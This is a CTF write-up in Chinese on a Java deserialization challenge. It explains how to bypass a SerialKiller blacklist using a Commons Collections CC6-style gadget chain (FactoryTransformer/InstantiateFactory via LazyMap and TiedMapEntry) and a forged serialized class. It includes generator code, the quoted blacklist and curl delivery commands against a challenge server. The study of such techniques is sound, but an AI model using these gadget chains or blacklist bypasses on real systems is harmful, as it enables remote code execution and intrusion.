# CC 门解法：从序列化字节到 `instanceof ShelfNote`

> 题面："你真的会 CC 链吗"；"这本书只收 base64，以 rO0 开头。黑名单开着。"
> 三门中唯一有**反序列化黑名单**（`SerialKiller`）的一门，也是唯一需要 gadget 链思维的一门。

---

## 〇、先给结论（两条路，都实测点亮过）

判定处只有两个分支能报账，其余全是干扰：

```java
Object obj = SerialKiller.deserialize(raw);
if (obj instanceof ShelfNote) {          // 分支 A：顶层对象就是 ShelfNote
    ((ShelfNote)obj).deliver();
} else if (ShelfNote.spoken()) {         // 分支 B：反序列化中途 new 出过 ShelfNote
    Shell.submit("cc", "FactoryTransformer#InstantiateFactory".getBytes());
}
```

| 路线 | payload | 机制 | 实测 |
|---|---|---|---|
| A1 直接序列化 `ShelfNote` | `payload_shelf.txt`（165 B） | 走 `instanceof` 分支 | ✅ 30093、30976 |
| B1 CC6 链 | `payload_cc6.txt`（996 B） | 走 `spoken()` 分支 | ✅ 31976、30505 |
| B2 HashMap 入口 | `payload_hashmap.txt`（976 B） | 同 CC6，换顶层容器 | ✅ 32450 |
| B3 Hashtable 入口 | `payload_hashtable.txt`（1048 B） | 同 CC6，换顶层容器 | ✅ 32548 |

CC1、`Carrier`+`SpeakNote`、ZipListCC2 都是**失败的尝试**，不是"另一条通的路"，文末会讲清为什么失败。

---

## 一、前置知识

### 1.1 Java 原生序列化是什么

`ObjectOutputStream.writeObject(obj)` 把对象写成一串字节，`ObjectInputStream.readObject()` 把它还原。这串字节里只有三样东西：

1. **类的全限定名字符串**（如 `ctf.blueshark.book.ShelfNote`）
2. **字段名 + 字段值**
3. 一些结构和类型标记

**它不写方法、不写构造器**。这一点是整道题的地基：你序列化的不是"那个类"，而是"那个类的形状"。反序列化时，服务端拿类名去**自己的** classpath 找类，用**服务端那份类**的方法和构造器。

`rO0` 是 base64 的开头。Java 序列化流的前 4 字节是 `AC ED 00 05`，base64 编码后正好是 `rO0AB...`——所以题面说"以 rO0 开头"，就是在要一份原生序列化字节流的 base64。

### 1.2 `readObject()`：按类名自动回调

这是反序列化最核心的机制，四个字拆开讲：**"按类名"** 决定调谁的钩子，**"自动"** 意思是你没写调用代码、JDK 自己调。

```mermaid
flowchart TD
    A[writeObject 写流: 类名 + 字段] --> B[readObject 读到对象标记]
    B --> C[resolveClass 按类名找类]
    C --> D{这个类有没有<br/>private void readObject?}
    D -->|有| E[JDK 反射调用它<br/>setAccessible 也照调]
    D -->|没有| F[defaultReadObject<br/>按字段名恢复字段]
    E --> G[对象还原完成]
    F --> G
```

- **按类名**：流里写 `java.util.HashSet`，JDK 就找 `HashSet`，检查**它**有没有 `readObject`；写 `ctf.blueshark.book.ShelfNote`，就找 `ShelfNote`。名字写错一个字符就 `ClassNotFoundException`。
- **自动**：JDK 在 `readOrdinaryObject` 里自己检查并调用，代码里永远不会出现 `obj.readObject()` 这一行。这叫**回调**——你只声明方法长什么样，框架在它选定的时机调你。

**gadget hunting 的本质就是找那些 `readObject` 里"有动作"的类**——会在还原过程中调 `hashCode()`、`equals()`、`put()` 的类。`HashSet`/`HashMap`/`Hashtable` 都是；`ShelfNote` 那种只有 `defaultReadObject` 的就不是。

### 1.3 冒牌类：为什么本地没有服务端 class 也能生成 payload

A1 路线要序列化一个 `ShelfNote`，但本地没有服务端的原件。不需要有——本地写一个"长得一样"的冒牌类即可：

```java
package ctf.blueshark.book;                    // ① 全限定名一致
import java.io.*;
import java.nio.charset.StandardCharsets;

public final class ShelfNote implements Serializable {
  private static final long serialVersionUID = 1L;   // ② UID 一致
  private byte[] spoken = "FactoryTransformer#InstantiateFactory".getBytes(StandardCharsets.UTF_8); // ③ 字段名+类型+值
}
```

只需对齐三样：
- **全限定类名**——决定服务端能否 `resolveClass` 找到类
- **`serialVersionUID = 1L`**——不一致 `InvalidClassException`
- **字段名 `spoken`、类型 `byte[]`**——服务端 `defaultReadObject` 按字段名恢复

**方法一个都不用写**：流里不写方法，服务端用它自己的 `deliver()` / `spoken()`。这就是为什么冒牌类 556 B、服务端真类 2208 B，照样能打通。

### 1.4 Commons Collections 与 "CC6" 这个名字

`CC` = 库名 `Apache Commons Collections`，本地那个 jar 是**版本 3.2.1**。`CC6` 是 **ysoserial 工具给 gadget 链的编号**（CC1/CC2/CC3/CC6…），跟库版本无关。

本题的链是 **CC6 形状**——用 `hashCode()` 入口 + `TiedMapEntry` + `LazyMap`——但终点不是经典的"执行任意命令"，而只是 `new ShelfNote()`，因为门要的是"构造器被调用"这个副作用。

---

## 二、源码：判定层与防护层

### 2.1 页面输入（`CcBook$Servlet.body`）

```java
String text = req.getParameter("b64");
if (text == null) {
    text = new String(req.getInputStream().readNBytes(1000000), StandardCharsets.US_ASCII);
}
if (!(text = text.replaceAll("\\s", "")).startsWith("rO0")) {
    throw new IllegalArgumentException("want base64, it starts with rO0");
}
return Base64.getMimeDecoder().decode(text);
```

先去掉所有空白，要求以 `rO0` 开头，再 base64 解码成字节。所以投递方式是 `b64` 参数 POST，payload 文件是一行 base64。

### 2.2 黑名单（`SerialKiller.resolveClass`）

```java
private static final Pattern[] BLACKLIST = new Pattern[]{
    Pattern.compile("org\\.apache\\.commons\\.collections\\.Transformer$"),
    Pattern.compile("org\\.apache\\.commons\\.collections\\.functors\\.InvokerTransformer$"),
    Pattern.compile("org\\.apache\\.commons\\.collections\\.functors\\.ChainedTransformer$"),
    Pattern.compile("org\\.apache\\.commons\\.collections\\.functors\\.ConstantTransformer$"),
    Pattern.compile("org\\.apache\\.commons\\.collections\\.functors\\.InstantiateTransformer$"),
    // ... collections4 对应几条、TemplatesImpl、BeanComparator
};

protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
    String name = desc.getName();
    for (Pattern pattern : BLACKLIST) {
        if (!pattern.matcher(name).find()) continue;
        throw new IOException("blocked " + name);
    }
    return super.resolveClass(desc);
}
```

**漏洞在"拦了什么"和"漏了什么"的差集**：

- 拦了：`Transformer`、`InvokerTransformer`、`ChainedTransformer`、`ConstantTransformer`、`InstantiateTransformer`、`TemplatesImpl`、`BeanComparator`
- **漏了**：`FactoryTransformer`、`InstantiateFactory`、`LazyMap`、`TiedMapEntry`、`HashSet`/`HashMap`/`Hashtable`

经典 CC 链的核心 transformer 全被拦，但 `FactoryTransformer` + `InstantiateFactory` 这一对**不在名单**——它能调 `Constructor.newInstance` 造对象，而造对象正是分支 B 需要的全部。

### 2.3 服务端 `ShelfNote`（触发条件）

```java
private static final ThreadLocal<Boolean> SPOKEN = ThreadLocal.withInitial(() -> Boolean.FALSE);
public static final String INSCRIPTION = "FactoryTransformer#InstantiateFactory";
private byte[] spoken = "FactoryTransformer#InstantiateFactory".getBytes(StandardCharsets.UTF_8);

public ShelfNote() {                       // 只有构造器置 TRUE
    SPOKEN.set(Boolean.TRUE);
}
public static boolean spoken() {           // 读一次就清掉
    boolean hit = Boolean.TRUE.equals(SPOKEN.get());
    SPOKEN.remove();
    return hit;
}
private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
    in.defaultReadObject();                // 反序列化不走构造器
}
public String deliver() {
    return Shell.submit("cc", this.spoken);
}
```

**关键矛盾**：分支 B 要 `spoken()` 返回 TRUE，只有 `new ShelfNote()` 能做到；但正常反序列化**不调用构造器**。所以必须在反序列化**过程中途**想办法 new 出一个 ShelfNote——这正是 CC6 要解决的。

还有个隐含条件：`SPOKEN` 是 `ThreadLocal`，反序列化和 `doPost` 的判断必须在**同一个请求线程**，两个才对得上。

### 2.4 报账（`Shell.submit` → `Lobby.offer`）

```java
private static final Pattern LINE = Pattern.compile("[\\p{IsHan}A-Za-z0-9#._:/(),\\-]{1,80}");

public static String submit(String book, byte[] spoken) {
    // 长度 1~80、不含 0/10/13、正则完全匹配
    String text = new String(spoken, StandardCharsets.UTF_8);
    if (!LINE.matcher(text).matches()) return "the shell only carries one short line";
    return Lobby.offer(book, text);          // POST /offer 报账 → 点亮
}
```

口令 `FactoryTransformer#InstantiateFactory`（含 `#`，36 字符）正好通过正则。两条路最终都汇到 `Lobby.offer("cc", 这串口令)`。

---

## 三、漏洞 → 利用

### 3.1 路线 A1：直接序列化 ShelfNote（最简单，先讲它）

**为什么能成**：`SerialKiller` 黑名单里全是 gadget 类，**没有拦 `ctf.blueshark.book.ShelfNote` 自己**。所以不需要任何链，直接把这个类的对象序列化进去就行。`spoken` 是实例字段、`defaultReadObject` 从流里恢复，值就是那串口令。

生成器 `AI-trace/codes/MakeShelf.java`：

```java
ByteArrayOutputStream bos = new ByteArrayOutputStream();
try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
    oos.writeObject(new ShelfNote());        // 冒牌类，字段已初始化成口令
}
System.out.println(Base64.getEncoder().encodeToString(bos.toByteArray()));
```

链路：`obj instanceof ShelfNote` → `deliver()` → `submit("cc", this.spoken)` → 正则放行 → `Lobby.offer` → 点亮。**实测 30093、30976 点亮。**

### 3.2 路线 B1：CC6 链——在反序列化中途 new 出 ShelfNote

整体触发链（反序列化阶段六步走完，`doPost` 才做判断）：

```mermaid
flowchart TD
    A[top = HashSet] --> B[HashSet.readObject<br/>逐个 put 元素]
    B --> C[HashMap.put → hash key<br/>→ key.hashCode]
    C --> D[TiedMapEntry.hashCode<br/>→ getValue → map.get key]
    D --> E[LazyMap.get<br/>key 缺失 → transform]
    E --> F[FactoryTransformer.transform]
    F --> G[InstantiateFactory.create<br/>→ Constructor.newInstance]
    G --> H[new ShelfNote<br/>构造器置 SPOKEN=TRUE]
    H --> I["doPost: spoken() 读 TRUE"<br/>→ submit cc → 点亮]
```

生成器 `AI-trace/codes/probe/MakeCC6.java`（逐句对应上图）：

```java
Transformer t = new FactoryTransformer(new InstantiateFactory(ShelfNote.class));
Map inner = new HashMap();
Map lazy = LazyMap.decorate(inner, t);
TiedMapEntry entry = new TiedMapEntry(lazy, "key");

HashSet set = new HashSet();
set.add(entry);                 // 本地构造时 hashCode 已触发一次
inner.clear();                  // ★ 关键：把 LazyMap 缓存的 key 清掉

ByteArrayOutputStream b = new ByteArrayOutputStream();
try (ObjectOutputStream o = new ObjectOutputStream(b)) { o.writeObject(set); }
System.out.print(Base64.getEncoder().encodeToString(b.toByteArray()));
```

**`inner.clear()` 是最容易踩的坑**：本地 `set.add(entry)` 时 `hashCode()` 已经触发过一次，`LazyMap` 把 `"key"` 写进了 inner。不清掉，服务端反序列化时 `get("key")` 发现 key 已存在就直接返回、`transform` 不再执行，链就断了。

**为什么 RASP 没拦**：RASP 的 SINKS 里有 `Method.invoke`、`Field.get/set`，**没有** `Constructor.newInstance`。`InstantiateFactory.create()` 内部那次 `new ShelfNote()` 走的是构造器，无人拦截。

### 3.3 四条入口：同一条链的四种起跑方式

图里那四条入口，本质是**同一条 CC6 链**，区别只在顶层容器——它们的 `readObject` 都会调 `hashCode()`，后面五步完全一样。三份生成器只换顶层容器那一行，核心 transformer 一字不改。

```mermaid
flowchart LR
    subgraph 入口层[四个 readObject 入口]
        H[HashSet]
        M[HashMap]
        T[Hashtable]
        B[BadAttributeValueExpException]
    end
    H --> KC[key.hashCode]
    M --> KC
    T --> KC
    B -.已失效.-> TS[toString]
    KC --> L[LazyMap.get]
    L --> F[FactoryTransformer]
    F --> G[InstantiateFactory.create]
    G --> N[new ShelfNote]
```

`javap -c -p` 反编译本机 JDK 的 `readObject`，第一手字节码证据：

| 入口 | `readObject` 里的调用 | 结论 | 实测 |
|---|---|---|---|
| `HashSet` | `HashMap.put(k,v)` → `hash(k)` → `k.hashCode()` | ✅ | ✅ 31976/30505 |
| `HashMap` | `invokestatic hash` → `putVal`，`hash(key)` 内调 `key.hashCode()` | ✅ | ✅ 32450 |
| `Hashtable` | `reconstitutionPut(...)` → `invokevirtual Object.hashCode` | ✅ | ✅ 32548 |
| `BadAttributeValueExpException` | **不调 `val.toString()`** | ❌ | 现代 JDK 已失效 |

**第四条要特别更正**：老 CC5 靠 `BAVE.readObject → val.toString()`，但 JDK 21/25 的字节码是——非 String 的 `val` 走 else 分支，只拼 `identityHashCode + "@" + className`，`toString()` 根本不执行（JDK-8019292 修复）。服务端是 JDK 9+（用了 `jakarta.servlet`），这条不通。

### 3.4 另外三份生成器（只换顶层容器）

`MakeHashMap.java`：

```java
Map top = new HashMap();
top.put(entry, "value");
inner.clear();
```

`MakeHashtable.java`：

```java
Map top = new Hashtable();
top.put(entry, "value");
inner.clear();
```

其余部分（`Transformer t = ...`、`lazy`、`entry`、`writeObject(set→top)`）与 MakeCC6 完全相同。

---

## 四、投进去就执行吗？（最常见的误解）

不是。投递只把字节送到位，"执行"发生在服务端反序列化时——而且不是把 payload 当代码跑，是**服务端的代码被数据带着走了某些路径**。

```mermaid
flowchart TD
    P[投递 base64] --> G1{① 黑名单<br/>SerialKiller resolveClass}
    G1 -->|拦下| X[反序列化中断]
    G1 -->|放行| G2{② 类可加载<br/>服务端 classpath 有这个类?}
    G2 -->|没有| X
    G2 -->|有| G3{③ serialVersionUID 一致?}
    G3 -->|不一致| X
    G3 -->|一致| G4{④ 触发条件成立<br/>如 LazyMap key 缺失}
    G4 -->|不成立| X
    G4 -->|成立| OK[走到 Lobby.offer 点亮]
```

两条路的"触发时刻"也不同：

- **shelf**：反序列化阶段什么都没发生，只是还原了一个对象；动作在反序列化**结束后** `doPost` 的 `instanceof` 判断里。
- **cc6**：触发发生在反序列化**过程中**——`HashSet.readObject` 把元素 `put` 回 map 时自动调 `hashCode()`，一步步带出整条链。

---

## 五、失败尝试（为什么它们不是"另一条路"）

| 尝试 | 失败原因 |
|---|---|
| `payload_cc1.txt`（`AnnotationInvocationHandler`） | JDK 21 模块封装 / `IncompleteAnnotationException`，实测未点亮 |
| `payload_speaknote.txt`（`Carrier`+`SpeakNote.open(){ new ShelfNote(); }`） | `Carrier.readObject` 里 `getMethod("open").invoke()` 被 RASP 拦，`open()` 不执行 |
| `payload_directnew.txt`（自定义 `readObject` 直调） | 服务端 classpath 没有这个类 → `ClassNotFoundException` 被吞 |
| `payload_ziplistcc2.txt` | 该文件实为 jar 列表回显探针，不是 ShelfNote 注入 |

`Carrier` 那条尤其值得记：**同样走 `invoke`，cc 门被拦、reflect 门却能过**——区别在于 RASP 的放行条件（见 reflect 门 writeup 的"RASP 放行清单"一节）。

---

## 六、编译与投递（本机验证）

```bash
cd ~/web/小蓝鲨的挑战
# A1：冒牌类 + 生成器（只需 JDK，无需任何 -cp）
javac -d cc/classes cc/codes/ShelfNote.java
javac -cp cc/classes -d cc/classes cc/codes/MakeShelf.java
java -cp cc/classes MakeShelf > payloads/payload_shelf.txt

# B1：CC6（classpath 给 CC 库的 jar，不要给 source_codes 源码目录）
javac -cp "$HOME/web/java/commons-collections-3.2.1.jar:cc/classes" -d cc/classes cc/codes/MakeCC6.java
java -cp "$HOME/web/java/commons-collections-3.2.1.jar:cc/classes" MakeCC6 > payloads/payload_cc6.txt
```

> **`source_codes/cc` 不要进 classpath**：那是源码目录，javac 会隐式编译里面的 `.java`（多出一堆 `org/` 目录），而且里面的完整版 `ShelfNote.java` 会**覆盖** 556 B 冒牌类，A1 路线就会失效。
> zsh 下 classpath 变量要写 `"${CC}:classes"`，`$CC:classes` 会被当成变量名。

投递与判据：

```bash
curl -sS -X POST 'http://challenge.imxbt.cn:PORT/cc/' \
  --data-urlencode 'b64@payloads/payload_shelf.txt' -o /dev/null -w '%{http_code}\n'
curl -sS 'http://challenge.imxbt.cn:PORT/' | grep -A3 'tome cc'
```

出现 `tome cc got` 且 `<em>已点亮</em>` 即为成功。POST 返回 303 是正常的（Servlet 里 `setStatus(303)` 跳回首页）。

---

## 七、知识点清单

1. 序列化流 = 类名 + 字段名 + 值，不含方法 → 冒牌类原理
2. `readObject()` 按类名自动回调 → gadget hunting 就是找"readObject 里有动作"的类
3. `serialVersionUID` 一致是反序列化的硬校验
4. `ThreadLocal` 跨反序列化与判定的线程内传递
5. 黑名单的"差集"思维：拦了经典 transformer，漏了 `FactoryTransformer`/`InstantiateFactory`
6. `LazyMap.get` 的 key 缺失触发 + `inner.clear()` 的必要性
7. `Constructor.newInstance` 不在 RASP SINKS 里
8. `HashSet`/`HashMap`/`Hashtable` 的 `readObject` 都调 `hashCode()`；`BAVE` 在现代 JDK 已失效
9. 投递 ≠ 执行：黑名单 / 类可加载 / UID / 触发条件，四关缺一不可
